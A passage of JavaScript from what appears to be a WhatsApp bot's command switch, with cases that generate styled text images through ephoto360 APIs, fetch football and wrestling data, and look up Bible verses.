        if (response.data?.status === true && response.data?.data?.image_url) {
            await conn.sendMessage(m.chat, {
                image: { url: response.data.data.image_url },
                caption: `> ${global.wm}`
            }, { quoted: m });
        } else {
            reply(`Failed to generate neon text.`);
        }
    } catch (error) {
        console.error('Neon text error:', error.message);
        reply(`Error: ${error.message}`);
    }
    
}
break
case 'metaltext':
case 'metallic':
case 'metallictxt': {
    const text = args.join(" ");
    if (!text) return reply(`*Example: ${prefix}metaltext Kevin*`);

    try {
        const apiUrl = `${global.wow}ephoto360/metallicText?apikey=${global.KevinApi}&text=${encodeURIComponent(text)}`;
        const response = await axios.get(apiUrl);

        if (response.data?.status === true && response.data?.data?.image_url) {
            await conn.sendMessage(m.chat, {
                image: { url: response.data.data.image_url },
                caption: `> ${global.wm}`
            }, { quoted: m });
        } else {
            reply(`Failed to generate metallic text.`);
        }
    } catch (error) {
        console.error('Metallic text error:', error.message);
        reply(`Error: ${error.message}`);
    }
    break;
}
case 'snowtext':
case 'snow':
case 'snowtxt': {
    const text = args.join(" ");
    if (!text) return reply(`*Example: ${prefix}snowtext Kevin*`);

    try {
        const apiUrl = `${global.wow}ephoto360/snowText?apikey=${global.KevinApi}&text=${encodeURIComponent(text)}`;
        const response = await axios.get(apiUrl);

        if (response.data?.status === true && response.data?.data?.image_url) {
            await conn.sendMessage(m.chat, {
                image: { url: response.data.data.image_url },
                caption: `> ${global.wm}`
            }, { quoted: m });
        } else {
            reply(`Failed to generate snow text.`);
        }
    } catch (error) {
        console.error('Snow text error:', error.message);
        reply(`Error: ${error.message}`);
    }
    break;
}
case 'icetext':
case 'ice':
case 'icetxt': {
    const text = args.join(" ");
    if (!text) return reply(`*Example: ${prefix}icetext Kevin*`);

    try {
        const apiUrl = `${global.wow}ephoto360/iceText?apikey=${global.KevinApi}&text=${encodeURIComponent(text)}`;
        const response = await axios.get(apiUrl);

        if (response.data?.status === true && response.data?.data?.image_url) {
            await conn.sendMessage(m.chat, {
                image: { url: response.data.data.image_url },
                caption: `> ${global.wm}`
            }, { quoted: m });
        } else {
            reply(`Failed to generate ice text.`);
        }
    } catch (error) {
        console.error('Ice text error:', error.message);
        reply(`Error: ${error.message}`);
    }
    
}
break
case 'purpletext':
case 'purple':
case 'purpletxt': {
    const text = args.join(" ");
    if (!text) return reply(`*Example: ${prefix}purpletext Kevin*`);

    try {
        const apiUrl = `${global.wow}ephoto360/purpleText?apikey=${global.KevinApi}&text=${encodeURIComponent(text)}`;
        const response = await axios.get(apiUrl);

        if (response.data?.status === true && response.data?.data?.image_url) {
            await conn.sendMessage(m.chat, {
                image: { url: response.data.data.image_url },
                caption: `> ${global.wm}`
            }, { quoted: m });
        } else {
            reply(`Failed to generate purple text.`);
        }
    } catch (error) {
        console.error('Purple text error:', error.message);
        reply(`Error: ${error.message}`);
    }
    break;
}
case 'lighttext':
case 'light':
case 'lighttxt': {
    const text = args.join(" ");
    if (!text) return reply(`*Example: ${prefix}lighttext Kelvin*`);

    try {
        const apiUrl = `${global.wow}ephoto360/lightText?apikey=${global.KevinApi}&text=${encodeURIComponent(text)}`;
        const response = await axios.get(apiUrl);

        if (response.data?.status === true && response.data?.data?.image_url) {
            await conn.sendMessage(m.chat, {
                image: { url: response.data.data.image_url },
                caption: `> ${global.wm}`
            }, { quoted: m });
        } else {
            reply(`Failed to generate light text.`);
        }
    } catch (error) {
        console.error('Light text error:', error.message);
        reply(`Error: ${error.message}`);
    }
    break;
}
case 'thundertext':
case 'thunder':
case 'thundertxt': {
    const text = args.join(" ");
    if (!text) return reply(`*Example: ${prefix}thundertext Kelvin*`);

    try {
        const apiUrl = `${global.wow}ephoto360/thunderText?apikey=${global.KevinApi}&text=${encodeURIComponent(text)}`;
        const response = await axios.get(apiUrl);

        if (response.data?.status === true && response.data?.data?.image_url) {
            await conn.sendMessage(m.chat, {
                image: { url: response.data.data.image_url },
                caption: `> ${global.wm}`
            }, { quoted: m });
        } else {
            reply(`Failed to generate thunder text.`);
        }
    } catch (error) {
        console.error('Thunder text error:', error.message);
        reply(`Error: ${error.message}`);
    }
    break;
}
case 'leavestext':
case 'leaves':
case 'leavestxt': {
    const text = args.join(" ");
    if (!text) return reply(`*Example: ${prefix}leavestext Kevin*`);

    try {
        const apiUrl = `${global.wow}ephoto360/leavesText?apikey=${global.KevinApi}&text=${encodeURIComponent(text)}`;
        const response = await axios.get(apiUrl);

        if (response.data?.status === true && response.data?.data?.image_url) {
            await conn.sendMessage(m.chat, {
                image: { url: response.data.data.image_url },
                caption: `> ${global.wm}`
            }, { quoted: m });
        } else {
            reply(`Failed to generate leaves text.`);
        }
    } catch (error) {
        console.error('Leaves text error:', error.message);
        reply(`Error: ${error.message}`);
    }
    
}
break
case 'hackertext':
case 'hacker':
case 'hackertxt': {
    const text = args.join(" ");
    if (!text) return reply(`*Example: ${prefix}hackertext Kevin*`);

    try {
        const apiUrl = `${global.wow}ephoto360/hackerText?apikey=${global.KevinApi}&text=${encodeURIComponent(text)}`;
        const response = await axios.get(apiUrl);

        if (response.data?.status === true && response.data?.data?.image_url) {
            await conn.sendMessage(m.chat, {
                image: { url: response.data.data.image_url },
                caption: `> ${global.wm}`
            }, { quoted: m });
        } else {
            reply(`Failed to generate hacker text.`);
        }
    } catch (error) {
        console.error('Hacker text error:', error.message);
        reply(`Error: ${error.message}`);
    }
    break;
}
case 'deviltext':
case 'devil':
case 'deviltxt': {
    const text = args.join(" ");
    if (!text) return reply(`*Example: ${prefix}deviltext Kevin*`);

    try {
        const apiUrl = `${global.wow}ephoto360/devilText?apikey=${global.KevinApi}&text=${encodeURIComponent(text)}`;
        const response = await axios.get(apiUrl);

        if (response.data?.status === true && response.data?.data?.image_url) {
            await conn.sendMessage(m.chat, {
                image: { url: response.data.data.image_url },
                caption: `> ${global.wm}`
            }, { quoted: m });
        } else {
            reply(`Failed to generate devil text.`);
        }
    } catch (error) {
        console.error('Devil text error:', error.message);
        reply(`Error: ${error.message}`);
    }
    break;
}
case 'vintagetext':
case 'vintage':
case 'vintagetxt': {
    const text = args.join(" ");
    if (!text) return reply(`*Example: ${prefix}vintagetext Kevin*`);

    try {
        const apiUrl = `${global.wow}ephoto360/vintageText?apikey=${global.KevinApi}&text=${encodeURIComponent(text)}`;
        const response = await axios.get(apiUrl);

        if (response.data?.status === true && response.data?.data?.image_url) {
            await conn.sendMessage(m.chat, {
                image: { url: response.data.data.image_url },
                caption: `> ${global.wm}`
            }, { quoted: m });
        } else {
            reply(`Failed to generate vintage text.`);
        }
    } catch (error) {
        console.error('Vintage text error:', error.message);
        reply(`Error: ${error.message}`);
    }
    break;
}
case 'wingslogo':
case 'wings':
case 'wingslog': {
    const text = args.join(" ");
    if (!text) return reply(`Example: ${prefix}wingslogo Kevin`);

    try {
        const apiUrl = `${global.wow}ephoto360/wingsLogo?apikey=${global.KevinApi}&text=${encodeURIComponent(text)}`;
        const response = await axios.get(apiUrl);

        if (response.data?.status === true && response.data?.data?.image_url) {
            await conn.sendMessage(m.chat, {
                image: { url: response.data.data.image_url },
                caption: `> ${global.wm}`
            }, { quoted: m });
        } else {
            reply(`Failed to generate wings logo.`);
        }
    } catch (error) {
        console.error('Wings logo error:', error.message);
        reply(`Error: ${error.message}`);
    }
    break;
}
case 'painttext':
case 'paint':
case 'painttxt': {
    const text = args.join(" ");
    if (!text) return reply(`*Example: ${prefix}painttext Kelvin*`);

    try {
        const apiUrl = `${global.wow}ephoto360/paintText?apikey=${global.KevinApi}&text=${encodeURIComponent(text)}`;
        const response = await axios.get(apiUrl);

        if (response.data?.status === true && response.data?.data?.image_url) {
            await conn.sendMessage(m.chat, {
                image: { url: response.data.data.image_url },
                caption: `> ${global.wm}`
            }, { quoted: m });
        } else {
            reply(`Failed to generate paint text.`);
        }
    } catch (error) {
        console.error('Paint text error:', error.message);
        reply(`Error: ${error.message}`);
    }
    
}
case 'naruto': {
    if (!text) return reply(`*Example: ${prefix}naruto Kevin*`);

    try {
        const apiUrl = `${global.wow}ephoto360/naruto?apikey=${global.KevinApi}&text=${encodeURIComponent(text)}`;
        const response = await axios.get(apiUrl);

        if (response.data?.status === true && response.data?.data?.image_url) {
            await conn.sendMessage(m.chat, {
                image: { url: response.data.data.image_url },
                caption: `> ${global.wm}`
            }, { quoted: m });
        } else {
            reply(`Failed to generate Naruto effect.`);
        }
    } catch (error) {
        console.error('Naruto error:', error.message);
        reply(`Error: ${error.message}`);
    }
    
}
break
case 'pubg':
case 'pubglogo': {
    if (!text) return reply(`*Example: ${prefix}pubglogo Kevin*`);

    try {
        const apiUrl = `${global.wow}ephoto360/pubgLogo?apikey=${global.KevinApi}&name=${encodeURIComponent(text)}`;
        const response = await axios.get(apiUrl);

        if (response.data?.status === true && response.data?.data?.image_url) {
            const resultUrl = response.data.data.image_url;
            
            // Check if it's a video (MP4) or image
            if (resultUrl.endsWith('.mp4')) {
                await conn.sendMessage(m.chat, {
                    video: { url: resultUrl },
                    caption: `> ${global.wm}`
                }, { quoted: m });
            } else {
                await conn.sendMessage(m.chat, {
                    image: { url: resultUrl },
                    caption: `> ${global.wm}`
                }, { quoted: m });
            }
        } else {
            reply(`Failed to generate PUBG Logo effect.`);
        }
    } catch (error) {
        console.error('PUBG Logo error:', error.message);
        reply(`Error: ${error.message}`);
    }
    
}
break
// ===== New Malvin ephoto360 commands =====
case 'blueneonlogo':
case 'blueneon': {
    if (!text) return reply(`*Example: ${prefix}blueneonlogo Kevin*`);

    try {
        const apiUrl = `${global.wow}ephoto360/blueNeonLogo?apikey=${global.KevinApi}&text=${encodeURIComponent(text)}`;
        const response = await axios.get(apiUrl);

        if (response.data?.status === true && response.data?.data?.image_url) {
            await conn.sendMessage(m.chat, {
                image: { url: response.data.data.image_url },
                caption: `> ${global.wm}`
            }, { quoted: m });
        } else {
            reply(`Failed to generate blue neon logo.`);
        }
    } catch (error) {
        console.error('Blue neon logo error:', error.message);
        reply(`Error: ${error.message}`);
    }
}
break
case 'dotaavatar':
case 'dota': {
    if (!text) return reply(`*Example: ${prefix}dotaavatar Kevin*`);

    try {
        const apiUrl = `${global.wow}ephoto360/dotaAvatar?apikey=${global.KevinApi}&name=${encodeURIComponent(text)}`;
        const response = await axios.get(apiUrl);

        if (response.data?.status === true && response.data?.data?.image_url) {
            await conn.sendMessage(m.chat, {
                image: { url: response.data.data.image_url },
                caption: `> ${global.wm}`
            }, { quoted: m });
        } else {
            reply(`Failed to generate Dota avatar.`);
        }
    } catch (error) {
        console.error('Dota avatar error:', error.message);
        reply(`Error: ${error.message}`);
    }
}
break
case 'dragonball809':
case 'dbz': {
    if (!text) return reply(`*Example: ${prefix}dragonball809 Kevin*`);

    try {
        const apiUrl = `${global.wow}ephoto360/dragonBall809?apikey=${global.KevinApi}&text=${encodeURIComponent(text)}`;
        const response = await axios.get(apiUrl);

        if (response.data?.status === true && response.data?.data?.image_url) {
            await conn.sendMessage(m.chat, {
                image: { url: response.data.data.image_url },
                caption: `> ${global.wm}`
            }, { quoted: m });
        } else {
            reply(`Failed to generate Dragon Ball text.`);
        }
    } catch (error) {
        console.error('Dragon Ball 809 error:', error.message);
        reply(`Error: ${error.message}`);
    }
}
break
case 'galaxycover': {
    if (!text) return reply(`*Example: ${prefix}galaxycover Kelvin*`);

    try {
        const apiUrl = `${global.wow}ephoto360/galaxyCover?apikey=${global.KevinApi}&name=${encodeURIComponent(text)}`;
        const response = await axios.get(apiUrl);

        if (response.data?.status === true && response.data?.data?.image_url) {
            await conn.sendMessage(m.chat, {
                image: { url: response.data.data.image_url },
                caption: `> ${global.wm}`
            }, { quoted: m });
        } else {
            reply(`Failed to generate galaxy cover.`);
        }
    } catch (error) {
        console.error('Galaxy cover error:', error.message);
        reply(`Error: ${error.message}`);
    }
}
break
case 'galaxyneon': {
    if (!text) return reply(`*Example: ${prefix}galaxyneon Kevin*`);

    try {
        const apiUrl = `${global.wow}ephoto360/galaxyNeon?apikey=${global.KevinApi}&text=${encodeURIComponent(text)}`;
        const response = await axios.get(apiUrl);

        if (response.data?.status === true && response.data?.data?.image_url) {
            await conn.sendMessage(m.chat, {
                image: { url: response.data.data.image_url },
                caption: `> ${global.wm}`
            }, { quoted: m });
        } else {
            reply(`Failed to generate galaxy neon text.`);
        }
    } catch (error) {
        console.error('Galaxy neon error:', error.message);
        reply(`Error: ${error.message}`);
    }
}
break
case 'lolavatar':
case 'lol': {
    if (!text) return reply(`*Example: ${prefix}lolavatar Kevin*`);

    try {
        const apiUrl = `${global.wow}ephoto360/lolAvatar?apikey=${global.KevinApi}&name=${encodeURIComponent(text)}`;
        const response = await axios.get(apiUrl);

        if (response.data?.status === true && response.data?.data?.image_url) {
            await conn.sendMessage(m.chat, {
                image: { url: response.data.data.image_url },
                caption: `> ${global.wm}`
            }, { quoted: m });
        } else {
            reply(`Failed to generate LoL avatar.`);
        }
    } catch (error) {
        console.error('LoL avatar error:', error.message);
        reply(`Error: ${error.message}`);
    }
}
break
case 'neonsignature':
case 'signature': {
    if (!text) return reply(`*Example: ${prefix}neonsignature Kevin*`);

    try {
        const apiUrl = `${global.wow}ephoto360/neonSignature?apikey=${global.KevinApi}&signature=${encodeURIComponent(text)}`;
        const response = await axios.get(apiUrl);

        if (response.data?.status === true && response.data?.data?.image_url) {
            await conn.sendMessage(m.chat, {
                image: { url: response.data.data.image_url },
                caption: `> ${global.wm}`
            }, { quoted: m });
        } else {
            reply(`Failed to generate neon signature.`);
        }
    } catch (error) {
        console.error('Neon signature error:', error.message);
        reply(`Error: ${error.message}`);
    }
}
break
case 'retroneon':
case 'retro': {
    if (!text) return reply(`*Example: ${prefix}retroneon Kevin*`);

    try {
        const apiUrl = `${global.wow}ephoto360/retroNeon?apikey=${global.KevinApi}&text=${encodeURIComponent(text)}`;
        const response = await axios.get(apiUrl);

        if (response.data?.status === true && response.data?.data?.image_url) {
            await conn.sendMessage(m.chat, {
                image: { url: response.data.data.image_url },
                caption: `> ${global.wm}`
            }, { quoted: m });
        } else {
            reply(`Failed to generate retro neon text.`);
        }
    } catch (error) {
        console.error('Retro neon error:', error.message);
        reply(`Error: ${error.message}`);
    }
}
break
case 'rovwallpaper':
case 'rov': {
    if (!text) return reply(`*Example: ${prefix}rovwallpaper Kevin*`);

    try {
        const apiUrl = `${global.wow}ephoto360/rovWallpaper?apikey=${global.KevinApi}&name=${encodeURIComponent(text)}`;
        const response = await axios.get(apiUrl);

        if (response.data?.status === true && response.data?.data?.image_url) {
            await conn.sendMessage(m.chat, {
                image: { url: response.data.data.image_url },
                caption: `> ${global.wm}`
            }, { quoted: m });
        } else {
            reply(`Failed to generate ROV wallpaper.`);
        }
    } catch (error) {
        console.error('ROV wallpaper error:', error.message);
        reply(`Error: ${error.message}`);
    }
}
break
case "underwater": {
const text = args.join(" ");
        if (!text) return reply(`*Example: ${prefix}underwater Kevin*`);
        
        try {
            await reply("Creating underwater text effect... Please wait");
            
            const axios = require('axios');
            const apiUrl = `https://api.princetechn.com/api/ephoto360/underwater?apikey=prince&text=${encodeURIComponent(text)}`;
            
            const response = await axios.get(apiUrl);
            
            if (response.data && response.data.success && response.data.result && response.data.result.image_url) {
                await conn.sendMessage(m.chat, {
                    image: { url: response.data.result.image_url },
                    caption: `> ${global.wm}`
                }, { quoted: m });
            } else {
                reply("Failed to generate underwater text. Please try again.");
            }
        } catch (error) {
            console.error("Error in underwater command:", error);
            reply("Error generating underwater text. Please try again later.");
        }
}
break
case "1917style": {
let q = args.join(" ");
    if (!q) {
      return reply(`*Example: ${prefix}1917style Kelvin*`);
    }

    const link = "https://en.ephoto360.com/1917-style-text-effect-523.html";

    try {
      let result = await ephoto(link, q);
      await conn.sendMessage(
        m.chat,
        { image: { url: result }, caption: `> ${global.wm}` },
        { quoted: m }
      );
    } catch (error) {
      console.error("Error in 1917style command:", error);
      reply("*An error occurred while generating the effect.*");
    }
}
break
case "multicoloredneon": {
let q = args.join(" ");
    if (!q) {
      return reply(`*Example: ${prefix}multicoloredneon Kevin*`);
    }

    const link = "https://en.ephoto360.com/create-multicolored-neon-light-signatures-591.html";

    try {
      let result = await ephoto(link, q);
      await conn.sendMessage(
        m.chat,
        { image: { url: result }, caption: `> ${global.wm}` },
        { quoted: m }
      );
    } catch (error) {
      console.error("Error in multicoloredneon command:", error);
      reply("*An error occurred while generating the effect.*");
    }
}
break
case "dragonball": {
let q = args.join(" ");
    if (!q) {
      return reply(`*Example: ${prefix}dragonball Kelvin*`);
    }

    const link = "https://en.ephoto360.com/create-dragon-ball-style-text-effects-online-809.html";

    try {
      let result = await ephoto(link, q);
      await conn.sendMessage(
        m.chat,
        { image: { url: result }, caption: `> ${global.wm}` },
        { quoted: m }
      );
    } catch (error) {
      console.error("Error in dragonball command:", error);
      reply("*An error occurred while generating the effect.*");
    }
}
break
case "pixelglitch": {
let q = args.join(" ");
    if (!q) {
      return reply(`*Example: ${prefix}pixelglitch Kevin*`);
    }

    const link = "https://en.ephoto360.com/create-pixel-glitch-text-effect-online-769.html";

    try {
      let result = await ephoto(link, q);
      await conn.sendMessage(
        m.chat,
        { image: { url: result }, caption: `> ${global.wm}` },
        { quoted: m }
      );
    } catch (error) {
      console.error("Error in pixelglitch command:", error);
      reply("*An error occurred while generating the effect.*");
    }
}
case "corntext": {
const text = args.join(" ");
        if (!text) return reply(`*Example: ${prefix}corntext Kelvin*`);
        
        try {
            await reply("🌽 Creating corn kernels text effect... Please wait ⏳");
            
            const apiUrl = `https://api.siputzx.my.id/api/m/textpro?url=https://textpro.me/create-artistic-3d-text-effects-from-corn-kernels-1177.html&text=${encodeURIComponent(text)}`;
            
            await conn.sendMessage(m.chat, {
                image: { url: apiUrl },
                caption: `> ${global.wm}`
            }, { quoted: m });
        } catch (error) {
            console.error("Error in corntext command:", error);
            reply("Error generating effect. Please try again.");
        }
}
break
case 'eplstandings':
case 'plstandings':
case 'premierleaguestandings':
    await sports.formatStandings('PL', 'Premier League', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'clstandings':
case 'championsleague':
    await sports.formatStandings('CL', 'UEFA Champions League', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'laligastandings':
case 'laliga':
    await sports.formatStandings('PD', 'La Liga', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'bundesligastandings':
case 'bundesliga':
    await sports.formatStandings('BL1', 'Bundesliga', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'serieastandings':
case 'seriea':
    await sports.formatStandings('SA', 'Serie A', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'ligue1standings':
case 'ligue1':
    await sports.formatStandings('FL1', 'Ligue 1', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'elstandings':
case 'europaleague':
    await sports.formatStandings('EL', 'Europa League', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'eflstandings':
case 'championship':
    await sports.formatStandings('ELC', 'EFL Championship', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'wcstandings':
case 'worldcup':
    await sports.formatStandings('WC', 'World Cup', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'eurosstandings':
    await sports.formatStandings('EUROS', 'Euros', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'fifastandings':
    await sports.formatStandings('FIFA', 'FIFA World Cup', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;

// ===== MATCHES COMMANDS =====
case 'eplmatches':
case 'plmatches':
    await sports.formatMatches('PL', 'Premier League', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'clmatches':
case 'championsleaguematches':
    await sports.formatMatches('CL', 'UEFA Champions League', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'laligamatches':
case 'pdmatches':
    await sports.formatMatches('PD', 'La Liga', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'bundesligamatches':
case 'bl1matches':
    await sports.formatMatches('BL1', 'Bundesliga', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'serieamatches':
case 'samatches':
    await sports.formatMatches('SA', 'Serie A', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'ligue1matches':
case 'fl1matches':
    await sports.formatMatches('FL1', 'Ligue 1', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'elmatches':
case 'europaleaguematches':
    await sports.formatMatches('EL', 'Europa League', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'eflmatches':
case 'elcmatches':
    await sports.formatMatches('ELC', 'EFL Championship', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'wcmatches':
case 'worldcupmatches':
    await sports.formatMatches('WC', 'World Cup', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'euromatches':
    await sports.formatMatches('EUROS', 'Euros', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'fifamatches':
    await sports.formatMatches('FIFA', 'FIFA World Cup', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;

// ===== TOP SCORERS COMMANDS =====
case 'eplscorers':
case 'plscorers':
    await sports.formatTopScorers('PL', 'Premier League', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'clscorers':
case 'championsleaguescorers':
    await sports.formatTopScorers('CL', 'UEFA Champions League', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'laligascorers':
case 'pdscorers':
    await sports.formatTopScorers('PD', 'La Liga', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'bundesligascorers':
case 'bl1scorers':
    await sports.formatTopScorers('BL1', 'Bundesliga', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'serieascorers':
case 'sascorers':
    await sports.formatTopScorers('SA', 'Serie A', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'ligue1scorers':
case 'fl1scorers':
    await sports.formatTopScorers('FL1', 'Ligue 1', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'elscorers':
case 'europaleaguescorers':
    await sports.formatTopScorers('EL', 'Europa League', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'eflscorers':
case 'elcscorers':
    await sports.formatTopScorers('ELC', 'EFL Championship', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'wcscorers':
case 'worldcupscorers':
    await sports.formatTopScorers('WC', 'World Cup', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'euroscorers':
    await sports.formatTopScorers('EUROS', 'Euros', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'fifascorers':
    await sports.formatTopScorers('FIFA', 'FIFA World Cup', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;

// ===== UPCOMING MATCHES COMMANDS =====
case 'eplupcoming':
case 'plupcoming':
    await sports.formatUpcomingMatches('PL', 'Premier League', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'clupcoming':
case 'championsleagueupcoming':
    await sports.formatUpcomingMatches('CL', 'UEFA Champions League', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'laligaupcoming':
case 'pdupcoming':
    await sports.formatUpcomingMatches('PD', 'La Liga', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'bundesligaupcoming':
case 'bl1upcoming':
    await sports.formatUpcomingMatches('BL1', 'Bundesliga', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'serieaupcoming':
case 'saupcoming':
    await sports.formatUpcomingMatches('SA', 'Serie A', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'ligue1upcoming':
case 'fl1upcoming':
    await sports.formatUpcomingMatches('FL1', 'Ligue 1', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'elupcoming':
case 'europaleagueupcoming':
    await sports.formatUpcomingMatches('EL', 'Europa League', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'eflupcoming':
case 'elcupcoming':
    await sports.formatUpcomingMatches('ELC', 'EFL Championship', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'wcupcoming':
case 'worldcupupcoming':
    await sports.formatUpcomingMatches('WC', 'World Cup', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'eurosupcoming':
    await sports.formatUpcomingMatches('EUROS', 'Euros', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'fifaupcoming':
    await sports.formatUpcomingMatches('FIFA', 'FIFA World Cup', { m, reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;

// ===== SEARCH COMMANDS =====
case 'teamsearch':
case 'teaminfo':
case 'clubinfo':
    const teamQuery = args.join(' ');
    await sports.searchTeam(teamQuery, { reply, conn, m });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'playersearch':
case 'player':
    const query = args.join(' ');
    await sports.searchPlayer(query, { reply, conn, m });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;

case 'venuesearch':
case 'venue':
    const venueQuery = args.join(' ');
    await sports.searchVenue(venueQuery, { reply, conn, m });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;

// ===== LIVE SCORES =====
case 'livescores':
case 'livescore':
case 'live':
    await sports.getLiveScores({ reply, conn, m });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;

// ===== FOOTBALL NEWS =====
case 'footballnews':
case 'soccernews':
case 'fnews':
    await sports.getFootballNews({ reply, conn, m });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;

// ===== WRESTLING COMMANDS =====
case 'wweevents':
case 'wrestlingevents':
    await sports.getWrestlingEvents({ reply, conn, m });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'wwenews':
case 'wrestlingnews':
    await sports.getWWENews({ reply, conn, m });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
case 'wweschedule':
case 'wrestlingschedule':
    await sports.getWWESchedule({ reply, conn, m });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
    
// ===== BETTING COMMANDS =====
case "betting":
case "betodds":
    await sports.formatBettingOdds({ reply });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;

// ===== LIVE HIGHLIGHTS =====
case 'highlights':
case 'livehighlights':
case 'matchhighlights':
    await sports.getLiveScoreHighlights({ reply, conn, m });
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;

// ===== HEAD-TO-HEAD (aliases) =====
case 'vs':
case 'headtohead':
case 'h2h':
case 'eventsearch': {
    const vsQuery = args.join(' ');
    const vsParts = vsQuery.split(/\s+vs\s+/i);
    if (vsParts.length !== 2 || !vsParts[0].trim() || !vsParts[1].trim()) {
        await reply(`❌ Please provide two teams separated by "vs". Example: ${prefix}vs Arsenal vs Chelsea`);
        break;
    }
    await sendPTT(conn, m.chat, getRandomAudio(), m);
    break;
}
case 'bible': {
const BASE_URL = "https://bible-api.com";

    try {
      // NOTE: bible-api.com needs the space between the book name and the
      // chapter:verse (e.g. "John 3:16") to tell them apart - it was
      // previously being stripped out here, which broke every lookup.
      let chapterInput = text.trim();
      if (!chapterInput) {
        return reply(mess.make.usage(prefix + command, "John 3:16"));
      }
      let chapterRes = await fetch(`${BASE_URL}/${encodeURIComponent(chapterInput)}`);
      if (!chapterRes.ok) {
        return reply(mess.make.error(`Couldn't find *"${chapterInput}"*. Example: ${prefix + command} John 3:16`));
      }
      
      let chapterData = await chapterRes.json();
      if (!chapterData?.verses?.length) {
        return reply(mess.make.error(`Couldn't find *"${chapterInput}"*. Example: ${prefix + command} John 3:16`));
      }
      let bibleChapter = `
*The Holy Bible*\n
*Chapter ${chapterData.reference}*\n
Type: ${chapterData.translation_name}\n
Number of verses: ${chapterData.verses.length}\n
*Chapter Content:*\n
${chapterData.text}\n`;
      
      reply(bibleChapter);
      await conn.sendMessage(m.chat, { react: { text: '📖', key: m.key } }).catch(() => {});
    } catch (error) {
      console.error('Bible API Error:', error.message);
      reply(mess.error);
    }
}
break
case "biblelist": {
try {
        // Liste des livres de la Bible
        const bibleList = `
📜 *Old Testament*:
1. Genesis
2. Exodus
3. Leviticus
4. Numbers
5. Deuteronomy
6. Joshua
7. Judges
8. Ruth
9. 1 Samuel
10. 2 Samuel
11. 1 Kings
12. 2 Kings
13. 1 Chronicles
14. 2 Chronicles
15. Ezra
16. Nehemiah
17. Esther
18. Job
19. Psalms
20. Proverbs
21. Ecclesiastes
22. Song of Solomon
23. Isaiah
24. Jeremiah
25. Lamentations
26. Ezekiel
27. Daniel
28. Hosea
29. Joel
30. Amos
31. Obadiah
32. Jonah
33. Micah
34. Nahum
35. Habakkuk
36. Zephaniah
37. Haggai
38. Zechariah
39. Malachi

📖 *New Testament*:
1. Matthew
2. Mark
3. Luke
4. John
5. Acts
6. Romans
7. 1 Corinthians
8. 2 Corinthians
9. Galatians
10. Ephesians
11. Philippians
12. Colossians
13. 1 Thessalonians
14. 2 Thessalonians
15. 1 Timothy
